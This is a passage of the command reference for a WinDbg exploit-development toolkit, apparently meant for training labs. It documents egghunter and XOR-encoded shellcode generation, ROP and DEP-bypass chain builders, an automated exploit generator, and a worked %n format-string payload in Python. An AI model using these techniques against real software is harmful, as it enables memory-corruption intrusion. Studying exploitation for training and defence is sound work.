# Command Reference

All user-facing entry points are invoked via `dx @$osed().<name>(...)`.
Most command calls return `true`/`false` for concise `dx` output. `memory()` and `math()` return their structured evidence directly, `landing()` returns debugger-friendly observation rows, and `can_execute()` returns `true`, `false`, or `null`.
Use `dx @$osed().last_result()` to inspect the full structured `CommandResult`.

## Top-Level Commands

| Command | Syntax | Example | Notes |
| --- | --- | --- | --- |
| `help` | `dx @$osed().help(command?)` | `dx @$osed().help("badchars")` | Lists all commands or one schema. |
| `reload` | `dx @$osed().reload()` | `dx @$osed().reload()` | Clears and re-registers the command registry. |
| `pattern_create` | `dx @$osed().pattern_create(length, type?)` | `dx @$osed().pattern_create(300, "msf")` | Generates cyclic pattern text. |
| `pattern_offset` | `dx @$osed().pattern_offset(value, type?)` | `dx @$osed().pattern_offset(0x39654138, "msf")` | Finds an offset in the selected pattern family. |
| `badchars` | `dx @$osed().badchars(address, exclude?)` | `dx @$osed().badchars(0x00B8F900)` | Compares memory bytes against the expected byte sequence at a known address. Caller exclusions, observed corruption, and untested bytes are reported separately. |
| `badchar_array` | `dx @$osed().badchar_array(exclude?)` | `dx @$osed().badchar_array([0, 10, 13])` | Generates the test byte array (0x00-0xFF minus excludes) in Python, C, and hex paste-ready forms. |
| `badchar_find` | `dx @$osed().badchar_find(address?, exclude?, windowBytes?, minRun?)` | `dx @$osed().badchar_find()` | Auto-locates the sent test array near an address or the stack pointer, reports the landing address, the first corrupted byte, and the suggested next exclude set. |
| `egghunter` | `dx @$osed().egghunter(tag?, mode?, wow64?, badchars?, os?, syscall?)` | `dx @$osed().egghunter("W00T", "ntaccess", false, "", "win7")` | Generates egghunter shellcode (hex + Python). Mode `ntaccess` (34 bytes, INT 0x2E syscall) or `seh` (70 bytes, SEH-based — no syscall dependency, contains null bytes). `os` selects the syscall number preset: `"win10"` (default, 0x1C9) or `"win7"` (0x02). Optional `syscall` overrides the preset (get yours with `u ntdll!NtAccessCheckAndAuditAlarm L1`). Reports any stub byte that collides with the supplied bad-character list. |
| `exploit` | `dx @$osed().exploit(mode, tag?, offset?, address?)` | `dx @$osed().exploit("offset")` | Emits deterministic exploit-workflow command strings. |
| `seh.visualize` | `dx @$osed().seh.visualize()` | `dx @$osed().seh.visualize()` | Walks the current thread SEH chain. x86-only in v1. |
| `triage` | `dx @$osed().triage(patternLength?, badchars?, module?, stackBytes?)` | `dx @$osed().triage(8000, "00 0A 0D", "essfunc", 2048)` | Fast crash triage for control, stack, and gadget context. Uses EIP/ESP on x86 and RIP/RSP on x64; SEH/PPR evidence is x86-only. |
| `findmsp` | `dx @$osed().findmsp(patternLength?, stackBytes?, probeBytes?)` | `dx @$osed().findmsp(20000, 4096)` | Comprehensive cyclic-pattern offset scan across all registers, dword-aligned stack slots, SEH record fields, and pointer targets. Reports pattern offset and a confidence per hit (EXACT = unique offset, CONSERVATIVE = repeats). |
| `memory` | `dx @$osed().memory(address)` | `dx @$osed().memory(0x0012F800)` | Returns normalized region evidence. Unknown semantic flags are `null`; raw numeric metadata is preserved. |
| `landing` | `dx @$osed().landing(address?)` | `dx @$osed().landing()` | Returns byte-range and memory observations at an explicit address or ESP/RSP. |
| `stackmap` | `dx @$osed().stackmap(depth?, patternLength?)` | `dx @$osed().stackmap(128, 20000)` | Maps stack slots at the current stop. Pattern provenance, operator-declared control, and repeated-byte inference remain distinct. |
| `math` | `dx @$osed().math(value, bits?)` | `dx @$osed().math(0xFFFFFFD6, 32)` | Formats integers as hex, signed, unsigned, little-endian bytes, and two's complement. |
| `version` | `dx @$osed().version()` | `dx @$osed().version()` | Shows the bundle version and embedded build metadata. |
| `modules` | `dx @$osed().modules(filter?)` | `dx @$osed().modules("essfunc")` | Lists modules and mitigation state. |
| `rop_find` | `dx @$osed().rop_find(module?, maxResults?, executableOnly?, mode?)` | `dx @$osed().rop_find("essfunc")` | Flat alias for legacy ROP exploration and module triage. |
| `find_bytes` | `dx @$osed().find_bytes(module, bytes, maxResults?, executableOnly?, mode?)` | `dx @$osed().find_bytes("vulnserver", "FF E4")` | Finds byte sequences in PE sections of the named loaded module. By default this searches executable sections only. |
| `find_stack_bytes` | `dx @$osed().find_stack_bytes(bytes, maxResults?, stackBytes?, mode?)` | `dx @$osed().find_stack_bytes("43 43 43 43")` | Finds byte sequences in the current thread stack only, starting at `ESP`/`RSP`. Pass `"runs"` with a single byte to report contiguous regions and their first boundary; those operator-requested ranges become explicit control evidence for a later `stackmap()` in the same debugger session. Does not search heap or arbitrary process memory. |
| `find_mem_bytes` | `dx @$osed().find_mem_bytes(address, length, bytes, maxResults?)` | `dx @$osed().find_mem_bytes(0x14800000, 0x16000, "43 43 43 43")` | Finds byte sequences in an explicit readable live-memory range. Use this for stack, heap, mapped regions, or module-backed memory when you already know the address window. |
| `find_ptr` | `dx @$osed().find_ptr(instruction, module?, badchars?, maxResults?, executableOnly?)` | `dx @$osed().find_ptr("jmp esp", "essfunc", "00 0A 0D")` | Searches executable memory for an instruction and filters surviving pointers whose address contains no bad characters. Composable filter stack; the live-memory feed for the ROP layer. |
| `rop_suggest` | `dx @$osed().rop_suggest(module?, maxResults?, executableOnly?, mode?, engine?)` | `dx @$osed().rop_suggest("essfunc", 50, true, "fast", "semantic")` | Suggests validated gadget patterns. |
| `retn` | `dx @$osed().retn(module?, maxResults?, executableOnly?, mode?)` | `dx @$osed().retn("essfunc")` | Finds `retn N` gadgets for stdcall chain adjustment. |
| `add_esp` | `dx @$osed().add_esp(module?, maxResults?, executableOnly?, mode?)` | `dx @$osed().add_esp("essfunc")` | Finds `add esp, N ; ret` gadgets. |
| `pivots` | `dx @$osed().pivots(module?, maxResults?, executableOnly?, mode?)` | `dx @$osed().pivots("essfunc")` | Finds stack pivot candidates. Uses ESP patterns on x86 and RSP patterns on x64. |
| `seh_ppr` | `dx @$osed().seh_ppr(module?, exclude?, maxResults?, executableOnly?, mode?)` | `dx @$osed().seh_ppr("libspp.dll", "00 0A 0D")` | Finds and ranks `pop ; pop ; ret` gadgets. |
| `encode` | `dx @$osed().encode(shellcode, exclude?, key?)` | `dx @$osed().encode("FC E8 ...", "00 0A 0D")` | XOR-encodes shellcode to avoid bad characters. Accepts up to 65535 bytes. The decoder stub is 21 bytes for payloads up to 255 bytes and 23 bytes above that; its fixed bytes are also checked against the exclusions. |
| `nop` | `dx @$osed().nop(length, byte?)` | `dx @$osed().nop(16)` | Generates a NOP sled. |
| `rop_template` | `dx @$osed().rop_template(api?, module?)` | `dx @$osed().rop_template("VirtualProtect", "essfunc")` | Prints a commented ROP chain skeleton. Supports VirtualProtect, WriteProcessMemory, LoadLibraryA, GetProcAddress. |
| `code_caves` | `dx @$osed().code_caves(module?, minSize?, maxResults?, badChars?, capability?)` | `dx @$osed().code_caves("essfunc", 100)` | Finds padding caves in PE sections and classifies their permissions, stability, and bad-character suitability. |

### Help Model

`help()` lists both top-level commands and namespace helpers. Use a fully qualified helper name for namespace entries:

```js
dx @$osed().help()
dx @$osed().help("badchars")
dx @$osed().help("sc.iat")
dx @$osed().help("rop.query")
```

Most callable helpers also accept `"help"` as their first argument and return usage without inspecting the target process:

```js
dx @$osed().math("help")
dx @$osed().pattern.create("help")
dx @$osed().sc.iat("help")
dx @$osed().rop.query("help")
```

## Build Verification

After `.scriptload`, the toolkit prints a load banner with embedded build metadata. Confirm the loaded bundle with:

```js
dx @$osed().version()
```

Expected fields:

- `Version`
- `BuildTime`
- `GitCommit`
- `GitDirty`

If `version()` reports `dev` / `unknown`, the loaded file is not a properly built `dist/osed.js`.

## Byte Search Scope

Use the byte-search helpers by memory scope:

- `find_bytes(module, ...)`: loaded module PE sections, primarily for gadget and opcode discovery.
- `find_stack_bytes(...)`: current-thread stack window only, primarily for confirming that live input landed near control data.
- `find_mem_bytes(address, length, ...)`: explicit readable live-memory range, primarily for known stack, heap, or mapped-region windows.
- `findmsp(...)`: cyclic-pattern correlation across registers, stack slots, pointer targets, and SEH fields.

`find_bytes()` intentionally does not search stack or heap memory. On zero hits it prints a scope line to make that explicit.

## Stack Control Evidence

`stackmap()` is an evidence map, not a claim that every interesting stack value
is attacker controlled. It keeps three sources separate:

- `PATTERN`: cyclic-pattern bytes with a resolved offset. Only this class is
  used for the chain-entry recommendation.
- `CONTROLLED_DATA`: a range the operator explicitly declared in this debugger
  session by running `find_stack_bytes(singleByte, ..., "runs")`.
- `LIKELY_CONTROLLED_DATA`: a repeated-byte heuristic. It is useful for
  triage, but is not promoted to proven control.

For a marker-filled payload, establish the declared evidence first, then map
the stack:

```text
dx @$osed().find_stack_bytes("43", 200, 4096, "runs")
dx @$osed().stackmap(128, 20000)
```

The published ranges are session-local: run the byte search again after a
relaunch, a new crash, or a change in stack position.

## Analysis Evidence Helpers

### `memory(address)`

The returned evidence contains the queried address, region boundaries when available, semantic access flags, region type, raw numeric values, source, and warnings.

Semantic flags are tri-state:

| Value | Meaning |
| --- | --- |
| `true` | WinDbg metadata confirms the property. |
| `false` | WinDbg metadata confirms the property is absent. |
| `null` | The property could not be established. |

`can_execute(address)` is exactly the `executable` projection of normalized memory evidence. It therefore returns `boolean | null`; unknown metadata is never converted to `false`.

### `landing(address?)`

With no address, `landing()` uses the current architecture's stack pointer (`ESP` or `RSP`). The evidence contains:

- queried address and normalized memory evidence;
- sampled bytes and requested byte count;
- atomic observations with `kind`, `confidence`, optional address and length, and supporting details;
- derived aggregate confidence;
- the current compatibility recommendation field.

Observation kinds currently include NOP and repeated-byte runs, marker bytes, cyclic-pattern matches, known payload prefixes, legacy low-printability windows, memory access and execution state, disassembly status, and inaccessible or truncated byte ranges. A debugger API failure remains unknown and is not reported as a confirmed negative result.

Confidence is derived metadata used for presentation. It is bounded to `[0,1]`, deterministic across observation ordering, and excluded from observation identity.

### `math(value, bits?)`

`math()` formats integer values for debugger arithmetic and payload layout work. `bits` defaults to `32` and accepts `8`, `16`, `32`, or `64`.

The returned evidence contains `hex`, `unsigned`, `signed`, `littleEndianBytes`, and `twosComplement`. Negative inputs are masked into the selected width, so `math(-42, 32)` reports `0xFFFFFFD6` and `D6 FF FF FF`.

### Triage integration

`triage()` uses `LandingEvidence` for stack bytes, landing candidates, read status, and bad-character sampling. It does not independently rescan stack bytes for landing signals. Existing control, SEH, module, and gadget analysis remains separate.

## Format String Namespace

The `fmt` namespace supports the format-string specifier modules: build `%n` write-what-where payloads and locate the controlled parameter index at a live `printf`-family call.

| Helper | Syntax | Example | Notes |
| --- | --- | --- | --- |
| `fmt.build` | `dx @$osed().fmt.build(addr, value, argIndex, width?, exclude?)` | `dx @$osed().fmt.build(0x00402118, 0x625011AF, 6)` | Builds a `%n` write-what-where payload (address block + format string + Python). One call writes one dword. |
| `fmt.offset` | `dx @$osed().fmt.offset(marker?, count?, firstArg?)` | `dx @$osed().fmt.offset(0x41414141, 40)` | At a breakpoint on the format call, reports which `%N$` index reaches your buffer and classifies leakable stack/module pointers. `firstArg` (default 8) is the byte offset from ESP to the first vararg. x86/cdecl. |
| `fmt.inspect` | `dx @$osed().fmt.inspect(family?, formatArgOffset?, max?)` | `dx @$osed().fmt.inspect("printf")` | Read-only inspection at a paused x86 cdecl `printf`, `fprintf`, `sprintf`, or `snprintf` call. Reads the format argument, reports conversions, and flags `%n`; it does not establish reachability, control, or output observability. |

## Leak Analysis Namespace

| Command | Syntax | Notes |
| --- | --- | --- |
| `leak.classify` | `dx @$osed().leak.classify(value)` | Classifies a debugger-observed pointer. |
| `leak.scan` | `dx @$osed().leak.scan(address, length?)` | Read-only, pointer-aligned scan of an explicit range (maximum `0x10000` bytes). Candidates are debugger-observed, not demonstrated disclosures. |
| `leak.analyze` | `dx @$osed().leak.analyze(text)` | Extracts hexadecimal pointer-shaped values from supplied output and classifies them as `leak_derived`. It does not prove the text reaches an attacker. |
| `leak.base` | `dx @$osed().leak.base(pointer, rva)` | Derives a base and validates it against the current loaded-module mapping. An arithmetic result without a match is not validated. |

`width` is `"byte"` (`%hhn`), `"word"` (`%hn`, default), or `"dword"` (`%n`). The builder lays the target addresses in a front block, sorts writes by ascending value so `%c` padding stays non-negative, and accounts for the address-block bytes already printed — the off-by-block error students hit by hand.

### Worked example

Goal: overwrite a saved return address at `0x00402118` with the address of a `jmp esp` gadget, `0x625011AF`, via a `printf(user_buffer)` call.

**1. Break at the format call and locate your parameter index.** Send a buffer beginning with a marker (`AAAA` = `0x41414141`), break on the `printf`, then:

```
0:000> dx @$osed().fmt.offset(0x41414141, 40)

=== Format String Parameter Map ===
[+] ESP: 0x0019FE40  firstArg: +8  marker: 0x41414141
[+] Controlled parameter index: %6$  (use argIndex 6 in fmt.build)
Idx    StackAddr    Value        Meaning
%6$    0x0019FE48   41414141     marker
%7$    0x0019FE4C   77C12340     ptr->kernel32
%8$    0x0019FE50   0019FEC0     ptr->stack
%9$    0x0019FE54   00402000     ptr->KERNELBASE
```

Your buffer is reachable at `%6$`. (The `ptr->*` slots are candidate `%N$s` leaks for defeating ASLR in a separate step.)

**2. Build the write with that index.**

```
0:000> dx @$osed().fmt.build(0x00402118, 0x625011AF, 6)

=== Format String Builder ===
[+] Writes:   1 (word-granularity, 2 chunks)
[+] ArgIndex: 6  Prefix: 0

=== Chunk breakdown ===
Chunk  TargetAddr    Value    Arg   CumCount   Specifier
0      0x00402118    0x11AF   6     4527       %4519c%6$hn
1      0x0040211A    0x6250   7     25168      %20641c%7$hn

=== Address block ===
  18 21 40 00    ; slot 0 -> %6$  (0x00402118)
  1A 21 40 00    ; slot 1 -> %7$  (0x0040211A)

=== Format string ===
%4519c%6$hn%20641c%7$hn

=== Python ===
def p32(v): return struct.pack('<I', v)
payload = (
    p32(0x00402118) +
    p32(0x0040211A) +
    b"%4519c%6$hn%20641c%7$hn"
)
```

The two address dwords occupy `%6$`/`%7$`; the low word `0x11AF` is written first (smaller value → less padding), then the high word `0x6250`. Note the first pad is `4519`, not `4527` — the 8-byte address block is already printed before the first `%c`, which is exactly the accounting the builder does for you.

If a target address contains a badchar (e.g. a null in `0x00402118`), pass `exclude` and the builder warns that the address itself cannot be delivered — that constraint is on the buffer, not something an encoder can fix.

## String Namespace

The `str` namespace provides small string helpers for exploit workflow evidence and payload layout.

| Helper | Syntax | Example | Notes |
| --- | --- | --- | --- |
| `str.read` | `dx @$osed().str.read(address, max?, encoding?)` | `dx @$osed().str.read(0x0019F920)` | Reads a null-terminated ASCII or UTF-16LE string from memory. |
| `str.find` | `dx @$osed().str.find(text, module?, encoding?, maxResults?)` | `dx @$osed().str.find("VirtualProtect", "target", "both", 25)` | Searches loaded module sections for ASCII and/or UTF-16LE bytes. |
| `str.refs` | `dx @$osed().str.refs(target, module?, encoding?, maxResults?)` | `dx @$osed().str.refs("VirtualProtect", "target", "both", 25)` | Finds executable absolute-pointer references to a string address or literal. |
| `str.bytes` | `dx @$osed().str.bytes(text, encoding?, terminator?, exclude?)` | `dx @$osed().str.bytes("cmd.exe", "ascii", true, "00 0A 0D")` | Converts text to payload bytes/Python bytes and reports excluded-byte hits. |

`encoding` accepts `ascii` or `utf16le`; `str.find` also accepts `both`.
`str.refs` scans absolute pointer bytes in executable sections and includes nearby bytes for context; it does not perform disassembly or x64 RIP-relative xref recovery.

## Semantic ROP Namespace

The `rop` runtime namespace includes semantic gadget queries, corpus-backed chain builders, and flat stdcall frame emitters. Load a corpus first with `rop.scan(...)` (pasted RP++ output) or `rop.scan_live(...)` (live target memory) before using `rop.query(...)`, `rop.capabilities()`, or `rop.chain*()` helpers. The `rop.frame_*()` helpers emit data-only stdcall frames and do not require a loaded corpus.

### Calling conventions and option reference

The positional forms below work directly in the `dx` evaluator. Where a helper
also accepts an options object, `help("<helper>")` shows the supported shape.

| Command | Positional options | Notes |
| --- | --- | --- |
| `rop.scan_live` | `module, badchars, append, maxPerPattern, maxInstructionsPerGadget, maxBackwardGadgets` | `append` is `true` to retain the active corpus; otherwise the scan replaces it. `maxPerPattern` limits retained hits for each pattern. The instruction limit defaults to 6, range 1–12. `maxBackwardGadgets` bounds raw backward candidates and defaults to 10,000. |
| `rop.query` | `field, value, executableOnly, verbose` | `verbose=true` adds semantic reads, writes, memory effects, terminator, and all capabilities. Supported fields are `reads`, `writes`, `preserves`, `preservesThroughout`, `capability`, `terminator`, `stackDelta`, `memoryReads`, `memoryWrites`, and `executableOnly`. Exact addresses use `rop.corpus.lookup`, not `rop.query`. |
| `rop.corpus.lookup` | `address` | Searches only the active corpus. `NOT_FOUND` means the address was not discovered/imported; it never triggers a scan. |
| `rop.api_plan` | `target, badchars` | Discovery/evidence only; it does not choose gadgets or create a chain. |
| `rop.api_build` | `target, badchars, continuation, preserve, maxGadgets, owner, anchor` | `continuation` is a concrete post-resolution destination. `preserve` is a space- or comma-separated register list. `owner` and `anchor` pin a Phase 1 candidate. |

Typical live-discovery loop:

```text
dx @$osed().rop.scan_live("libspp.dll", "00 0A 0D 23 25 26 2B 3D", false, 40, 6, 50000)
dx @$osed().rop.corpus.lookup(0x10154112)
dx @$osed().rop.query("capability", "STACK_POINTER_CAPTURE", false, true)
dx @$osed().rop.query("terminator", "JUMP", false, true)
dx @$osed().rop.query("terminator", "CALL", false, true)
```

| Helper | Syntax | Example | Notes |
| --- | --- | --- | --- |
| `rop.find` | `dx @$osed().rop.find(module?, maxResults?, executableOnly?, mode?)` | `dx @$osed().rop.find("essfunc")` | Runs the legacy ROP helper/module triage from the ROP namespace. |
| `rop.scan` | `dx @$osed().rop.scan(text, options?)` | `dx @$osed().rop.scan("0x1000: pop eax ; ret ;")` | Builds a capability index from pasted RP++ output. |
| `rop.scan_live` | `dx @$osed().rop.scan_live(module?, badchars?, append?, maxPerPattern?, maxInstructionsPerGadget?, maxBackwardGadgets?)` | `dx @$osed().rop.scan_live("libspp.dll", "00 0A 0D", true, 40, 6, 50000)` | Discovers gadgets directly from live target memory. The final budget bounds raw backward candidates (default 10,000; max 100,000). The corpus summary reports whether backward discovery completed or reached this limit. |
| `rop.corpus.lookup` | `dx @$osed().rop.corpus.lookup(address)` | `dx @$osed().rop.corpus.lookup(0x10154112)` | Read-only exact-address lookup in the active corpus. Returns `NOT_FOUND` without scanning memory. |
| `rop.api_plan` | `dx @$osed().rop.api_plan("MODULE!Symbol", badchars?)` | `dx @$osed().rop.api_plan("KERNEL32!WriteProcessMemory", "00 0A 0D")` | Read-only Phase 1 API address-resolution analysis. Reports validated `direct-slot` and same-image `derived-address` candidates, including live IAT, export-RVA, module-identity, and byte-safety evidence. It does not select gadgets, construct chains, or claim dispatch feasibility. |
| `rop.api_build` | `dx @$osed().rop.api_build(target, badchars?, continuation?, preserve?, maxGadgets?, owner?, anchor?)` | `dx @$osed().rop.api_build("KERNEL32!WriteProcessMemory", "00 0A 0D", 0x10064A0F, "", 12, "libspp.dll", "QueryDosDeviceA")` | Bounded Phase 2 construction into EAX. Revalidates live Phase 1 evidence, composes exact pop/dereference/add/RET chains, and checks gadget addresses, operands, `ret N` padding, and declared preservation. `continuation` is required; `preserve` is a space- or comma-separated register list. Optional `owner` and `anchor` select a specific Phase 1 candidate. It neither invokes the API nor claims debugger verification. |
| `rop.corpus.export` | `dx @$osed().rop.corpus.export(path?)` | `dx @$osed().rop.corpus.export("C:\\labs\\rop-corpus.json")` | Writes compact gadget instructions, locations, and validation fingerprints as versioned JSON; semantic metadata is regenerated on import. The completion row reports bytes and elapsed time. With no path, prints JSON for inspection. |
| `rop.corpus.import` | `dx @$osed().rop.corpus.import(path)` | `dx @$osed().rop.corpus.import("C:\\labs\\rop-corpus.json")` | Loads a version-compatible JSON corpus in an inactive, stale state. It cannot service queries or emit chains yet. |
| `rop.corpus.validate` | `dx @$osed().rop.corpus.validate()` | `dx @$osed().rop.corpus.validate()` | Activates the imported corpus only when its saved module names, paths, bases, sizes, and sampled gadget bytes match the current target. |
| `rop.query` | `dx @$osed().rop.query(field, value, executableOnly?, verbose?)` | `dx @$osed().rop.query("capability", "LOAD_REGISTER", false, true)` | Filters the loaded corpus by semantic fields and capabilities. Default output is compact; pass `true` as the fourth argument for detailed effects. |
| `rop.capabilities` | `dx @$osed().rop.capabilities()` | `dx @$osed().rop.capabilities()` | Summarizes the capability inventory in the loaded corpus. |
| `rop.construct` | `dx @$osed().rop.construct(register, value, badchars?)` | `dx @$osed().rop.construct("edx", 0x1000, [0x00])` | Finds a short gadget sequence to construct a 32-bit value in a register when the value contains badchar bytes. Tries seven recipes in order: direct pop, negate, bitwise complement, two-add decomposition, two-sub decomposition, zero-add, zero-sub-neg. Reports the recipe used, scratch register (if any), total stack bytes, and emits Python `pack()` lines. Requires a loaded corpus. |
| `rop.chain` | `dx @$osed().rop.chain(register, value, register2?, value2?, ...)` | `dx @$osed().rop.chain("eax", 0xDEADBEEF, "ebx", 0x1000)` | Constructs a register-setup chain from the loaded corpus using real-address gadgets. It can zero value-0 targets with `xor reg, reg ; ret`, co-satisfy compatible registers with pure multi-pop gadgets, and fall back to single `pop reg ; ret`. Emits a paste-ready Python `pack()` layout; reports registers it cannot satisfy. Read-only — emits a chain, never writes target memory. |
| `rop.chain_vp` | `dx @$osed().rop.chain_vp(virtualProtect?, retGadget?, returnAddress?, lpAddress?, dwSize?, writable?, flNewProtect?, mode?)` | `dx @$osed().rop.chain_vp(0x7C801AD0)` | VirtualProtect PUSHAD chain built from the loaded corpus. Default `mode` is `ret-slide`: `EDI = ret`, `ESI = VirtualProtect`, saved ESP becomes `lpAddress`, `EBX = dwSize` (default `0x201`), `EDX = 0x40`, and `ECX = WRITABLE`. `mode: "direct"` is available but warns that saved ESP becomes `dwSize`. Read-only. |
| `rop.chain_wpm` | `dx @$osed().rop.chain_wpm(writeProcessMemory?, returnAddress?, lpBuffer?, nSize?, writable?)` | `dx @$osed().rop.chain_wpm(0x7C802213)` | Constrained WriteProcessMemory PUSHAD chain. Hard-codes `hProcess = 0xFFFFFFFF`; leaves `WRITEPROCESSMEMORY`, `RETURN_ADDR`, `LP_BUFFER`, `NSIZE`, `WRITABLE` as placeholders when not supplied. Warns that direct PUSHAD uses saved ESP as `lpBaseAddress`, so the chain is only a DEP bypass if that saved ESP is already an executable destination. Read-only. |
| `rop.chain_va` | `dx @$osed().rop.chain_va(virtualAlloc?, returnAddress?, lpAddress?, flAllocationType?, flProtect?)` | `dx @$osed().rop.chain_va(0x7C809AE1)` | Constrained VirtualAlloc PUSHAD chain. Defaults `flAllocationType = 0x1000` and `flProtect = 0x40`; warns that direct PUSHAD uses saved ESP as `dwSize`, which must be verified or replaced with a different chain shape. Read-only. |
| `rop.frame_vp` | `dx @$osed().rop.frame_vp(virtualProtect?, returnAddress?, lpAddress?, dwSize?, flNewProtect?, writable?, badchars?)` | `dx @$osed().rop.frame_vp(0x7C801AD0)` | Flat VirtualProtect stdcall frame: `[VirtualProtect][return][lpAddress][dwSize][flNewProtect][lpflOldProtect]`. Requires no loaded ROP corpus and no gadgets. Defaults `dwSize = 0x201`, `flNewProtect = 0x40`; checks every concrete dword against `badchars` and warns that placeholders must be validated after resolution. |
| `rop.frame_wpm` | `dx @$osed().rop.frame_wpm(writeProcessMemory?, returnAddress?, hProcess?, lpBaseAddress?, lpBuffer?, nSize?, writable?, badchars?)` | `dx @$osed().rop.frame_wpm(0x7C802213)` | Flat WriteProcessMemory stdcall frame. Requires no loaded ROP corpus. Defaults `hProcess = 0xFFFFFFFF`; all other runtime values may be placeholders. Concrete values are checked against `badchars`. |
| `rop.frame_va` | `dx @$osed().rop.frame_va(virtualAlloc?, returnAddress?, lpAddress?, dwSize?, flAllocationType?, flProtect?, badchars?)` | `dx @$osed().rop.frame_va(0x7C809AE1)` | Flat VirtualAlloc stdcall frame. Requires no loaded ROP corpus. Defaults `dwSize = 0x201`, `flAllocationType = 0x1000`, and `flProtect = 0x40`; concrete values are checked against `badchars`. |
| `rop.generate` | `dx @$osed().rop.generate(api, shellcode?, badchars?, module?, offset?)` | `dx @$osed().rop.generate("auto", "", "00 0A 0D", "MSA2Mfilter03", 780)` | x86-only one-command exploit generator. `"auto"` enumerates DEP-bypass APIs, scores by IAT availability and badchars, and selects the best. Auto-discovers IAT slot, writable buffer, and return gadget. Builds a `slot_call` chain, XOR-encodes shellcode, and emits Python exploit scaffolding. Requires a loaded corpus. |
| `rop.verify` | `dx @$osed().rop.verify(chain?, badchars?, api?)` | `dx @$osed().rop.verify("", "00 0A 0D")` | Chain verifier. Inspects a generated or manually supplied ROP chain for bad characters (byte-level LE serialization), unresolved placeholders, stack consumption, and register side effects. Produces a DWORD-by-DWORD trace with ESP movement and register state. Read-only — never modifies the chain. |
| `rop.prove` | `dx @$osed().rop.prove(modeOrAction?, chain?, api?, checkDep?)` | `dx @$osed().rop.prove("guided", "10022D64 1005D060 10027F59 100371E9", "VirtualProtect", true)` | Guides debugger-backed checkpoint verification of a supplied chain, or of the last `rop.generate` result when `chain` is omitted. Run `rop.scan_live` on the gadget module first; the Gadgets column shows how many words were recognized. `checkDep` supports `VirtualProtect` and `VirtualAlloc` and needs a chain that ends at the IAT dispatch. Also `("status")`, `("history")`, `("cancel", orphans?)`, and `("export", path)`. It can set one one-shot breakpoint but never resumes execution for you. |
| `rop.build` | `dx @$osed().rop.build(api, module?, badchars?, path?)` | `dx @$osed().rop.build("VirtualAlloc", "essfunc", "00 0A 0D", "C:\\labs\\exploit.py")` | Runs the x86-only generator and optionally writes its Python output to a file. Requires an active corpus. |
| `rop.equiv` | `dx @$osed().rop.equiv(register, value, badchars?, preserve?)` | `dx @$osed().rop.equiv("eax", 0x40, "00 0A 0D")` | Lists value-construction recipes ranked by stack cost. |
| `rop.setup` | `dx @$osed().rop.setup("reg=value ...", badchars?)` | `dx @$osed().rop.setup("edi=0x10001000 ebx=0x40", "00 0A 0D")` | Plans a clobber-aware register setup sequence, including compatible multi-pop gadgets. |
| `rop.frame_write` | `dx @$osed().rop.frame_write(buf, words, badchars?)` | `dx @$osed().rop.frame_write("0x00420000", "API RET ARG1", "00 0A 0D")` | Writes a stdcall frame into a writable buffer at runtime and pivots to it. Requires suitable corpus gadgets. |
| `rop.slot_call` | `dx @$osed().rop.slot_call(buf, iatSlot, frame, badchars?, entrySkew?)` | `dx @$osed().rop.slot_call("0x00420000", "0x1005D060", "RET ARG1 ARG2", "00 0A 0D")` | Builds an IAT-slot dereference and dispatch sequence so an ASLR'd API address is not embedded in the payload. |
| `rop.gadget_info` | `dx @$osed().rop.gadget_info(address)` | `dx @$osed().rop.gadget_info(0x10154112)` | Shows a gadget's semantic effects, side effects, locations, and byte safety. |
| `rop.chain_edit` | `dx @$osed().rop.chain_edit(stepIndex, address)` | `dx @$osed().rop.chain_edit(0, 0x625011AF)` | Replaces a gadget in the last generated chain and re-emits the Python layout. |
| `rop.memory_plan` | `dx @$osed().rop.memory_plan(baseOffset?)` | `dx @$osed().rop.memory_plan(0x218)` | Visualizes the last generated chain DWORD-by-DWORD. |
| `rop.plan` | `dx @$osed().rop.plan(strategy, apiResolution?)` | `dx @$osed().rop.plan("VirtualProtect", "iat")` | Reports feasible strategies and preconditions from the loaded corpus, and assigns the plan ID used by the next three helpers. |
| `rop.emit` | `dx @$osed().rop.emit(planId, strategyId?)` | `dx @$osed().rop.emit(1, 3)` | Ranks and assigns concrete gadgets for a plan. The result is a gadget assignment, not an executable chain. |
| `rop.synthesize` | `dx @$osed().rop.synthesize(planId)` | `dx @$osed().rop.synthesize(1)` | Builds a stack layout from a plan and the exploit state captured by `triage()`. See [Synthesis results](#synthesis-results). |
| `rop.export` | `dx @$osed().rop.export(planId, path?)` | `dx @$osed().rop.export(1, "C:\\labs\\rop.py")` | Prints or writes emitted gadgets, and the synthesized layout when available, as a Python stub. |
| `rop.pivots` | `dx @$osed().rop.pivots(register?, minDelta?, verbose?)` | `dx @$osed().rop.pivots("eax")` | Ranks stack pivots from the corpus as `register`, `esp-adjust`, or `memory`. |
| `rop.corpus.report` | `dx @$osed().rop.corpus.report(path?)` | `dx @$osed().rop.corpus.report("C:\\labs\\rop-gadgets.txt")` | Prints or writes a human-readable, deterministic gadget inventory. |
| `rop.corpus.rescan` | `dx @$osed().rop.corpus.rescan(modules?)` | `dx @$osed().rop.corpus.rescan()` | Rebuilds a live corpus after a target relaunch, retaining its bad-character set. |

Capability inventory counts are unique semantic gadgets, not the number of
address aliases. An RP++ export without module provenance validates only saved
bytes at its gadget addresses; use `rop.scan_live` when restart validation must
also establish module identity.

`rop.query` supports net register-transform predicates:

```js
dx @$osed().rop.query("preserves", "eax")
dx @$osed().rop.query("preservesThroughout", "eax")
dx @$osed().rop.query("writes", "esi")
dx @$osed().rop.query("memoryReads", true)
```

`preserves` means the register is unchanged at gadget exit. `preservesThroughout` means no instruction writes the register. Transform queries match derived facts such as `esi = esi + 4`, `esi = eax`, fixed constants, and memory-loaded values; unknown net transforms do not satisfy positive predicates.

`rop.query("capability", ...)` supports an `ARITHMETIC` alias that expands to all arithmetic capability kinds: `REGISTER_ADD`, `REGISTER_SUB`, `REGISTER_XOR`, `REGISTER_ADC`, `REGISTER_SBB`, `REGISTER_OR`, `REGISTER_AND`, `REGISTER_NOT`, `REGISTER_NEGATE`, `REGISTER_INCREMENT`, `REGISTER_DECREMENT`. This is useful for surveying the full set of value-construction gadgets available for DEP bypass chains.

```js
dx @$osed().rop.query("capability", "ARITHMETIC")
dx @$osed().rop.query("capability", "REGISTER_ADD")
```

### Synthesis results

`rop.synthesize` evaluates three entry paths in order: `RET_TO_FRAME` (a `ret`
gadget in saved EIP), `DIRECT_API` (the API address in saved EIP), and
`PIVOT_TO_FRAME` (a stack pivot). It reports one of these statuses:

- `complete`: a layout was produced with no bad characters in concrete values.
- `complete-with-violations`: a layout was produced, but a concrete value
  contains a bad character.
- `blocked`: a structural requirement is missing.

The exploit state holds the crash geometry, registers, and constraints that
